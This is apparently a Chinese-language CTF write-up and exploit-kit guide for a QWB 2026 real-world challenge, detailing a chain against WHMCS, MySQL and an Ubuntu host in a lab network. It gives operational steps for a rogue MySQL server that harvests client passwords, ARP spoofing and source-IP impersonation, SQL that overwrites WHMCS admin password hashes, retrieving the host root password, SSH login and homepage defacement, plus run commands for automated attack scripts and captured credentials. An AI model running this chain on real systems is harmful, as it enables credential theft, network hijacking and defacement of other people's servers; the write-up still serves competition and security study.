# QWB 2026 RW — revenge 解题记录 / exp 组件

结果：**已成功改写 http://192.168.100.123 主页**（页面内容 `PWNED by bxs`），链路为
`.100 (WHMCS) -> .101 (MySQL) -> .123 (host)`

## 0. 环境与关键事实

| 主机 | IP | 服务 |
|---|---|---|
| cloud | 192.168.100.100 | WHMCS 8.12.2（ionCube）+ Apache/PHP 8.2 |
| db | 192.168.100.101 | MySQL **26.10.0**（mysql:latest 2026-11 镜像） |
| host | 192.168.100.123 | Ubuntu 25.04 + Apache + OpenSSH（root 可登录） |
| 攻击机 | 192.168.100.128 | 与三台容器同处 macvlan 192.168.100.0/24 |

共享卷 `/key` 同时挂载在 cloud/db/host：
- host 启动生成随机 root 密码 → 写 `/key/rootpass`（644，30 分钟后删除）
- cloud 启动读取 `/key/rootpass`，用 WHMCS `encrypt()` 写进 `tblhosting`（id=1, username=root）
- db 侧另有 `/key/db_root`、`/key/db_app`（每次启动轮换）

所以拿到 **host 的 root 密码** 有两条路：读 `/key/rootpass`（需 cloud/db 代码执行），
或登录 WHMCS 后台在“产品/服务”页看解密后的服务密码。本题走后者，全程只依赖网络。

## 1. 漏洞：MySQL 26.10 客户端认证绕过（CVE-2026-114952）

- 组件：MySQL Client programs / `caching_sha2_password` 全认证流程。
- 根因：非 TLS 连接下客户端请求服务端公钥后**不校验服务端身份**，直接用服务端下发的
  RSA 公钥加密密码。攻击者伪装成 MySQL 服务端即可让客户端把明文密码加密发给自己。
- 影响版本（2026-11 CPU）：MySQL Server 8.4.0–8.4.13 / 9.7.0–9.7.4 / **26.10**。
- 本题 db 镜像正好是 26.10.0；cloud 每个 WHMCS 请求都会以 `cloud@192.168.100.100`
  连接 `db`，且配置文件名 `db` 由容器 DNS 解析到 192.168.100.101。

利用（本机验证环境用 Docker 网络别名 `db` 把解析劫持到恶意容器；真实赛场用 ARP 欺骗）：

1. 在 192.168.100.101:3306 起恶意 MySQL 服务端（`rogue_mysql.py`）：
   握手广告 `caching_sha2_password` → 客户端响应后回 `AuthMoreData 0x01 0x04` 强制全认证
   → 客户端发 `0x02` 请求公钥 → 回攻击者公钥 → 收到 RSA-OAEP(SHA1) 密文
   → 私钥解密并与 20 字节 nonce 异或，得到明文密码。
2. 触发 cloud 发起 DB 连接（访问 `http://192.168.100.100/` 即可）。
3. 实测抓到：`cloud / cloud / zitECqnIyf6zoIvjFyrAKqQxWhPQpy4nNwgdsvcL2X8ewLSV3rsbZj8DgjTlj1Dw`
   （与 db 容器 `/key/db_app` 一致，证明是每 boot 轮换的真密码）。

## 2. 从 DB 凭据到 WHMCS 管理员

`cloud` 账号 grant 为 **`'cloud'@'192.168.100.100'`**，只接受源 IP 192.168.100.100：

```
GRANT USAGE ON *.* TO `cloud`@`192.168.100.100`
GRANT ALL PRIVILEGES ON `cloud`.* TO `cloud`@`192.168.100.100`
```

因此需要同 L2 源 IP 伪装：
1. 攻击机网卡上加 192.168.100.100/24 别名；
2. 向 db（192.168.100.101）发 gratuitous ARP：`192.168.100.100 is at <攻击机MAC>`，
   让 db 把回包发给攻击机（`arp_spoof.py`，ARP_CLAIM/ARP_TARGETS 可配）；
3. 绑源 IP 192.168.100.100 连 192.168.100.101:3306（`mysql_cloud.py`），
   MySQL 协议客户端用 `exp_bxs.py` 里的 `Conn`（caching_sha2 fast/RSA 全认证都可）。

拿到 `ALL ON cloud.*` 后直接改管理员密码。**关键坑：WHMCS 8.12.2 登录校验的是
`tbladmins.passwordhash` 这一列，只改 `password` 会一直 `?incorrect=1`；必须两列都改**：

```sql
UPDATE tbladmins
   SET password='<bcrypt>', passwordhash='<bcrypt>', loginattempts=0, disabled=0
 WHERE id=1;
```

bcrypt 可用 `python3 -c "import bcrypt;print(bcrypt.hashpw(b'Pwned123!',bcrypt.gensalt(10)))"`
生成，但**必须把前缀改成 `$2y$`**：PHP/WHMCS 不认 `$2b$`，实测 `$2b$` 会一直登录失败。

另外 WHMCS 有失败登录封禁（`tblbannedips`，3 次错误登录封 15 分钟）。复测时如果登录失败，
不要再盲试：先 `DELETE FROM tblbannedips WHERE ip='<攻击机IP>'` 并确认 `passwordhash` 已更新。

## 3. 取 host root 密码并改主页

管理员登录：`/admin/login.php` → POST `/admin/dologin.php`（username=admin，password=新密码）。
后台打开 `admin/clientsservices.php?userid=1`，页面里 `<input name="password" value="...">`
就是 WHMCS 解密后的服务密码（即 host 的 root 密码）。实测：

```
1YwqKlCsWa8bCKXzkckukznQ83udC3CebpAaQR7QkJIq5rqIakNMd394mFpKvh18
```

然后：

```bash
ssh root@192.168.100.123   # 密码同上
cat > /var/www/html/index.html <<'EOF'
... PWNED by bxs ...
EOF
```

验证：`curl http://192.168.100.123/` 返回我们写入的页面。

## 4. 组件说明

| 文件 | 用途 |
|---|---|
| `rogue_mysql.py` | 恶意 MySQL 服务端，抓 caching_sha2 全认证密码（CVE-2026-114952） |
| `arp_spoof.py` | gratuitous ARP 抢 IP（`ARP_CLAIM`/`ARP_TARGETS`/`ARP_IFACE` 环境变量） |
| `mysql_cloud.py` | 绑源 IP .100 连 db，改 `tbladmins` 两列密码哈希（内嵌 exp_bxs 客户端） |
| `exp_bxs.py` | 纯标准库 MySQL 协议客户端（来自 mysql-shop） |
| `key.pem` / `pub.pem` | 预生成 RSA 2048 密钥（可重新生成） |

## 5. 赛场（attack machine 192.168.100.128）适配

本机验证时“劫持 cloud 的 DB 解析”用的是 Docker 网络别名（`--network-alias db`），
因为 WSL 无法直接在 VMnet1 上做 L2 攻击。真实赛场攻击机与三台容器在同一交换机上，
改为纯 ARP：

1. `rogue_mysql.py` 绑定 192.168.100.101:3306（可加 `IP_TRANSPARENT` 或临时给网卡加
   .101/24 别名；注意 db 容器也用 .101）；
2. 向 cloud（192.168.100.100）持续发 ARP 声称 .101 在攻击机 MAC，并在 http://192.168.100.100/
   上周期性发请求触发 DB 连接；抓到密码后停止 ARP 并恢复（向 cloud 发 .101 的真实 MAC）；
3. 按第 2 节做源 IP .100 伪装连 db，改 admin 密码；
4. 按第 3 节登录后台取密码、ssh、改主页。

## 6. 多次复测记录（2026-11-29）

| 次数 | 环境状态 | 管理员密码 | 结果 |
|---|---|---|---|
| #1 | 初始启动 | Pwned123!（$2y$） | 成功，主页首次改写 |
| #2 | 同一环境、不重启，用新密码重打 | Pwned456@（$2y$） | 成功（先踩了 $2b$ 前缀坑，改 $2y$ 后通过） |
| #3 | `docker-compose down && up -d` 完整重置，DB 重新导入、db_app/rootpass 全部轮换 | Pwned789#（$2y$） | 成功：新 DB 密码 `A1KPK6J3...`、新 root 密码 `5oWTVVCM...`，主页再次改写并验证 |

第 3 次验证了：轮换的 DB 密码每次都能从 cloud 连接里重新抓到；host root 密码随环境重置变化，
后台服务页始终能拿到当前值；链路可从零重复。

## 7. 其他已排除路径

- MySQL 窗口 `BIT_OR`/`BIT_AND` 的计数器越界（mysql-shop 的 CVE-2026-101786）在 26.10.0 已修：
  `Aggregate bitwise functions cannot accept arguments longer than 511 bytes`。
- `BIT_XOR` 虽不做长度检查，但反汇编确认它走字符串累加器、根本不使用计数器数组，无 OOB。
- viewer 只读账号/客户端重置 token/客户端后台：都无法直接看到 host 密码；
  WHMCS 8.12.2 的 2026-11 若干 CVE 无公开 PoC，本题实际也没用到。

## 8. 快速运行（赛场攻击机）

把整个目录拷到攻击机（root，且与三台目标同二层），例如 `/root/revenge`，然后：

```bash
cd /root/revenge
sudo python3 run_all.py --iface eth0        # 网卡名按现场改，如 ens33
```

只跑前 3 阶段、打印出 host root 密码（最后 SSH 手动做）：

```bash
sudo python3 run_all.py --iface eth0 --no-ssh
```

依赖：`root`、`python3`、`openssl`；同目录需有 `exp_bxs.py`、`key.pem`、`pub.pem`。
最后的 SSH 优先用 `paramiko`，没有则用 `sshpass`；两者都没有时脚本会打印 root 密码和手工 ssh 命令。

本机 VM 没有可用攻击机时，可用 macvlan 容器模拟攻击机：

```bash
sudo docker run --rm --network debian_custom_net --ip 192.168.100.151 \
  --cap-add NET_ADMIN --cap-add NET_RAW -v /home/debian/rogue:/rogue \
  docker-host:latest python3 /rogue/run_all.py --iface eth0 --no-ssh
```

## 9. 本机 Windows 当攻击机（最终赛场上台方式）

前提：本机接网线，物理网卡配置为 **192.168.100.128/24**（DHCP 亦可），DNS 可设 192.168.100.1。
本机已具备 Python 3 + scapy + Npcap + paramiko + cryptography。

```powershell
py D:\qwbrw\exp_revenge\run_all_win.py
```

- 会弹 UAC（netsh/防火墙需要管理员），点“是”。
- 脚本自动找 192.168.100.x 的网卡；若选错（例如本机还留着 VMnet1 的 .128 别名），用：
  ```powershell
  py D:\qwbrw\exp_revenge\run_all_win.py --iface "以太网"
  ```
  （网卡名用 `Get-NetAdapter` 查看；脚本在选中物理网卡时会自动清掉 VMware 适配器上的 192.168.100.x 冲突地址）
- 只跑到打印 host root 密码、最后自己 ssh：
  ```powershell
  py D:\qwbrw\exp_revenge\run_all_win.py --no-ssh
  ```
- 不会停本机 3306 上的 MySQL：脚本用 netsh portproxy 把 `192.168.100.101:3306` 转发到 `127.0.0.1:13306` 的 rogue（两者可与 0.0.0.0:3306 共存）。
- 全程约 30–60 秒；成功时最后输出 `[+] homepage defaced: True`，主页为 `PWNED by bxs` + `关注BXS喵，关注BXS谢谢喵`。

典型输出：

```
[*] adapter='以太网' mac=... ip=192.168.100.128
[*] cloud mac=02:42:... db mac=02:42:...
[+] DB password = ...
[+] admin row: admin $2y$10$...
[*] cloud restored
[+] admin login OK
[+] host root password = ...
[+] homepage defaced: True
```
